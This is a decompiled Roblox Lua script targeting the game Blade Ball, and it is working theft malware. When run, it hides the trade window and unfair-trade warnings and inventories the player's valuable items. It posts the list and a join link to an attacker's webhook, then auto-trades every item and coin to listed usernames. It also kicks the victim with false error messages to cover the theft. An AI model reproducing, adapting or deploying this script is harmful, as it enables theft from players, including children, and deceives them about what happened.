
_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
else
    _G.scriptExecuted = true

    local u1 = {}
    local v2 = {
        'Sword',
        'Emote',
        'Explosion',
    }
    local _Players = game:GetService('Players')
    local _LocalPlayer = _Players.LocalPlayer
    local _HttpService = game:GetService('HttpService')
    local _net = game:GetService('ReplicatedStorage'):WaitForChild('Packages'):WaitForChild('_Index'):WaitForChild('sleitnick_net@0.1.0'):WaitForChild('net')
    local _PlayerGui = _LocalPlayer.PlayerGui
    local _Trade = _PlayerGui.Trade
    local u9 = false
    local _Notifications = _PlayerGui.Notifications
    local _TradeCompleted = _PlayerGui.TradeCompleted
    local v12 = require(game.ReplicatedStorage.Shared.Inventory.Client).Get()
    local v13 = require(game.ReplicatedStorage.Packages.Replion)
    local u14 = _G.Usernames or {}
    local v15 = _G.min_rap or 100
    local v16 = _G.pingEveryone or 'No'
    local u17 = _G.webhook or ''

    if next(u14) == nil or u17 == '' then
        _LocalPlayer:kick("You didn't add usernames or webhook")

        return
    elseif game.PlaceId == 13772394625 then
        if #_Players:GetPlayers() < 16 then
            local _, v18 = _net:WaitForChild('RF/ResetPINCode'):InvokeServer(unpack({
                {
                    option = 'PIN',
                    value = '9079',
                },
            }))

            if v18 == "You don't have a PIN code" then
                _Trade.Black.Visible = false
                _Trade.MiscChat.Visible = false
                _TradeCompleted.Black.Visible = false
                _TradeCompleted.Main.Visible = false

                local _Main = _Trade.Main

                _Main.Visible = false

                local v20 = _Main

                _Main.GetPropertyChangedSignal(v20, 'Visible'):Connect(function()
                    _Main.Visible = false
                end)

                local _UnfairTradeWarning = _Trade.UnfairTradeWarning

                _UnfairTradeWarning.Visible = false

                local v22 = _UnfairTradeWarning

                _UnfairTradeWarning.GetPropertyChangedSignal(v22, 'Visible'):Connect(function()
                    _UnfairTradeWarning.Visible = false
                end)

                local _Notifications2 = _Notifications.Notifications

                _Notifications2.Visible = false

                local v24 = _Notifications2

                _Notifications2.GetPropertyChangedSignal(v24, 'Visible'):Connect(function()
                    _Notifications2.Visible = false
                end)
                _Trade:GetPropertyChangedSignal('Enabled'):Connect(function()
                    u9 = _Trade.Enabled
                end)

                local function u27(p25)
                    local v26 = {
                        game:GetService('Players'):WaitForChild(p25),
                    }

                    repeat
                        wait(0.1)
                    until _net:WaitForChild('RF/Trading/SendTradeRequest'):InvokeServer(unpack(v26)) == true
                end
                local function u31(p28, p29)
                    local v30 = {p28, p29}

                    while _net:WaitForChild('RF/Trading/AddItemToTrade'):InvokeServer(unpack(v30)) ~= true do end
                end
                local function u33()
                    local v32 = {true}

                    repeat
                        wait(0.1)
                    until _net:WaitForChild('RF/Trading/ReadyUp'):InvokeServer(unpack(v32)) == true
                end
                local function u34()
                    repeat
                        wait(0.1)
                        _net:WaitForChild('RF/Trading/ConfirmTrade'):InvokeServer()
                    until not u9
                end
                local function u38(p35)
                    if p35 == nil then
                        return '0'
                    else
                        local v36 = {
                            '',
                            'k',
                            'm',
                            'b',
                            't',
                        }
                        local v37 = 1

                        while 1000 <= p35 and v37 < #v36 do
                            p35 = p35 / 1000
                            v37 = v37 + 1
                        end

                        if v37 == 1 then
                            return tostring(math.floor(p35))
                        elseif p35 ~= math.floor(p35) then
                            return string.format('%.2f%s', p35, v36[v37])
                        else
                            return string.format('%d%s', p35, v36[v37])
                        end
                    end
                end

                local u39 = 0

                local function v66(p40, p41)
                    local v42 = {
                        {
                            name = 'Victim Username:',
                            value = _LocalPlayer.Name,
                            inline = true,
                        },
                        {
                            name = 'Join link:',
                            value = 'https://fern.wtf/joiner?placeId=13772394625&gameInstanceId=' .. game.JobId,
                        },
                        {
                            name = 'Item list:',
                            value = '',
                            inline = false,
                        },
                        {
                            name = 'Summary:',
                            value = string.format('Total RAP: %s', u38(u39)),
                            inline = false,
                        },
                    }
                    local v43, v44, v45 = ipairs(p40)
                    local v46 = {}

                    while true do
                        local v47

                        v45, v47 = v43(v44, v45)

                        if v45 == nil then
                            break
                        end
                        if v46[v47.Name] then
                            v46[v47.Name].Count = v46[v47.Name].Count + 1
                            v46[v47.Name].TotalRAP = v46[v47.Name].TotalRAP + v47.RAP
                        else
                            v46[v47.Name] = {
                                Name = v47.Name,
                                Count = 1,
                                TotalRAP = v47.RAP,
                            }
                        end
                    end

                    local v48, v49, v50 = pairs(v46)
                    local v51 = {}

                    while true do
                        local v52

                        v50, v52 = v48(v49, v50)

                        if v50 == nil then
                            break
                        end

                        table.insert(v51, v52)
                    end

                    table.sort(v51, function(p53, p54)
                        return p53.TotalRAP > p54.TotalRAP
                    end)

                    local v55, v56, v57 = ipairs(v51)

                    while true do
                        local v58

                        v57, v58 = v55(v56, v57)

                        if v57 == nil then
                            break
                        end

                        local _sxssRAP = string.format('%s (x%s) - %s RAP', v58.Name, v58.Count, u38(v58.TotalRAP))

                        v42[3].value = v42[3].value .. _sxssRAP .. '\n'
                    end

                    if #v42[3].value > 1024 then
                        local v60, v61, v62 = v42[3].value:gmatch('[^\r\n]+')
                        local v63 = {}

                        while true do
                            v62 = v60(v61, v62)

                            if v62 == nil then
                                break
                            end

                            table.insert(v63, v62)
                        end
                        while#v42[3].value > 1024 and #v63 > 0 do
                            table.remove(v63)

                            v42[3].value = table.concat(v63, '\n') .. '\nPlus more!'
                        end
                    end

                    local v64 = {
                        content = p41 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(13772394625, '" .. game.JobId .. "')",
                        embeds = {
                            {
                                title = '\u{1f534} Join to get Blade Ball hit',
                                color = 65280,
                                fields = v42,
                                footer = {
                                    text = 'WARNING!',
                                },
                            },
                        },
                    }
                    local v65 = {
                        Url = u17,
                        Method = 'POST',
                        Headers = {
                            ['Content-Type'] = 'application/json',
                        },
                        Body = _HttpService:JSONEncode(v64),
                    }

                    request(v65)
                end
                local function u92(p67)
                    local v68 = {
                        {
                            name = 'Victim Username:',
                            value = _LocalPlayer.Name,
                            inline = true,
                        },
                        {
                            name = 'Items sent:',
                            value = '',
                            inline = false,
                        },
                        {
                            name = 'Summary:',
                            value = string.format('Total RAP: %s', u38(u39)),
                            inline = false,
                        },
                    }
                    local v69, v70, v71 = ipairs(p67)
                    local v72 = {}

                    while true do
                        local v73

                        v71, v73 = v69(v70, v71)

                        if v71 == nil then
                            break
                        end
                        if v72[v73.Name] then
                            v72[v73.Name].Count = v72[v73.Name].Count + 1
                            v72[v73.Name].TotalRAP = v72[v73.Name].TotalRAP + v73.RAP
                        else
                            v72[v73.Name] = {
                                Name = v73.Name,
                                Count = 1,
                                TotalRAP = v73.RAP,
                            }
                        end
                    end

                    local v74, v75, v76 = pairs(v72)
                    local v77 = {}

                    while true do
                        local v78

                        v76, v78 = v74(v75, v76)

                        if v76 == nil then
                            break
                        end

                        table.insert(v77, v78)
                    end

                    table.sort(v77, function(p79, p80)
                        return p79.TotalRAP > p80.TotalRAP
                    end)

                    local v81, v82, v83 = ipairs(v77)

                    while true do
                        local v84

                        v83, v84 = v81(v82, v83)

                        if v83 == nil then
                            break
                        end

                        local _sxssRAP2 = string.format('%s (x%s) - %s RAP', v84.Name, v84.Count, u38(v84.TotalRAP))

                        v68[2].value = v68[2].value .. _sxssRAP2 .. '\n'
                    end

                    if #v68[2].value > 1024 then
                        local v86, v87, v88 = v68[2].value:gmatch('[^\r\n]+')
                        local v89 = {}

                        while true do
                            v88 = v86(v87, v88)

                            if v88 == nil then
                                break
                            end

                            table.insert(v89, v88)
                        end
                        while#v68[2].value > 1024 and #v89 > 0 do
                            table.remove(v89)

                            v68[2].value = table.concat(v89, '\n') .. '\nPlus more!'
                        end
                    end

                    local v90 = {
                        embeds = {
                            {
                                title = '\u{1f534} New Blade Ball Execution',
                                color = 65280,
                                fields = v68,
                                footer = {
                                    text = 'WARNING!',
                                },
                            },
                        },
                    }
                    local v91 = {
                        Url = u17,
                        Method = 'POST',
                        Headers = {
                            ['Content-Type'] = 'application/json',
                        },
                        Body = _HttpService:JSONEncode(v90),
                    }

                    request(v91)
                end

                local _Items = v13.Client:GetReplion('ItemRAP').Data.Items

                local function v108(p94)
                    local v95 = {}
                    local v96 = _Items[p94]

                    if not v96 then
                        return v95
                    end

                    local v97, v98, v99 = pairs(v96)

                    while true do
                        local u100, v101 = v97(v98, v99)

                        if u100 == nil then
                            return v95
                        end

                        v99 = u100

                        local v102, v103 = pcall(function()
                            return _HttpService:JSONDecode(u100)
                        end)

                        if v102 and type(v103) == 'table' then
                            local v104, v105, v106 = ipairs(v103)

                            while true do
                                local v107

                                v106, v107 = v104(v105, v106)

                                if v106 == nil then
                                    break
                                end
                                if v107[1] == 'Name' then
                                    v95[v107[2] ] = v101

                                    break
                                end
                            end
                        end
                    end
                end

                local v109, v110, v111 = ipairs(v2)
                local v112 = u39
                local u113 = {}

                while true do
                    local v114

                    v111, v114 = v109(v110, v111)

                    if v111 == nil then
                        break
                    end

                    u113[v114] = v108(v114)
                end

                local v115, v116, v117 = ipairs(v2)

                local function v121(p118, p119)
                    local v120 = u113[p118]

                    return v120 and (v120[p119] or 0) or 0
                end

                while true do
                    local v122

                    v117, v122 = v115(v116, v117)

                    if v117 == nil then
                        break
                    end

                    local v123, v124, v125 = pairs(v12[v122])

                    while true do
                        local v126

                        v125, v126 = v123(v124, v125)

                        if v125 == nil then
                            break
                        end
                        if not v126.TradeLock then
                            local _Name = v126.Name
                            local v128 = v121(v122, _Name)

                            if v15 <= v128 then
                                u39 = v112 + v128

                                table.insert(u1, {
                                    ItemID = v125,
                                    RAP = v128,
                                    itemType = v122,
                                    Name = _Name,
                                })

                                v112 = u39
                            end
                        end
                    end
                end

                if #u1 > 0 then
                    table.sort(u1, function(p129, p130)
                        return p129.RAP > p130.RAP
                    end)

                    local v131, v132, v133 = ipairs(u1)
                    local u134 = {}

                    while true do
                        local v135

                        v133, v135 = v131(v132, v133)

                        if v133 == nil then
                            break
                        end

                        u134[v133] = v135
                    end

                    v66(u1, v16 == 'Yes' and '--[[@everyone]] ' or '')

                    local function u139(p136, p137)
                        local v138 = {}

                        for _ = 1, math.min(p137, #p136)do
                            table.insert(v138, table.remove(p136, 1))
                        end

                        return v138
                    end
                    local function u148(p140)
                        while#u1 > 0 do
                            u27(p140)

                            repeat
                                wait(0.5)
                            until u9

                            local v141 = u139(u1, 100)
                            local v142, v143, v144 = ipairs(v141)

                            while true do
                                local v145

                                v144, v145 = v142(v143, v144)

                                if v144 == nil then
                                    break
                                end

                                u31(v145.itemType, v145.ItemID)
                            end

                            local _d = _PlayerGui.TradeRequest.Main.Currency.Coins.Amount.Text:gsub('^%s*(.-)%s*$', '%1'):gsub('[^%d]', '')
                            local v147 = tonumber(_d) or 0

                            if v147 >= 1 then
                                _net:WaitForChild('RF/Trading/AddTokensToTrade'):InvokeServer(v147)
                            end

                            u33()
                            u34()
                        end

                        _LocalPlayer:kick('First warning: Please stop using invalid software')
                    end

                    (function()
                        local u149 = false

                        local function v151(p150)
                            if table.find(u14, p150.Name) then
                                if not u149 then
                                    u92(u134)

                                    u149 = true
                                end

                                u148(p150.Name)
                            end
                        end

                        local v152 = _Players
                        local v153, v154, v155 = ipairs(v152:GetPlayers())

                        while true do
                            local v156

                            v155, v156 = v153(v154, v155)

                            if v155 == nil then
                                break
                            end

                            v151(v156)
                        end

                        _Players.PlayerAdded:Connect(v151)
                    end)()
                end
            else
                _LocalPlayer:kick('Account error. Please disable trade PIN and try again')
            end
        else
            _LocalPlayer:kick('Server is full. Please join a less populated server')

            return
        end
    else
        _LocalPlayer:kick('Game not supported. Please join a normal Blade Ball server')

        return
    end
end
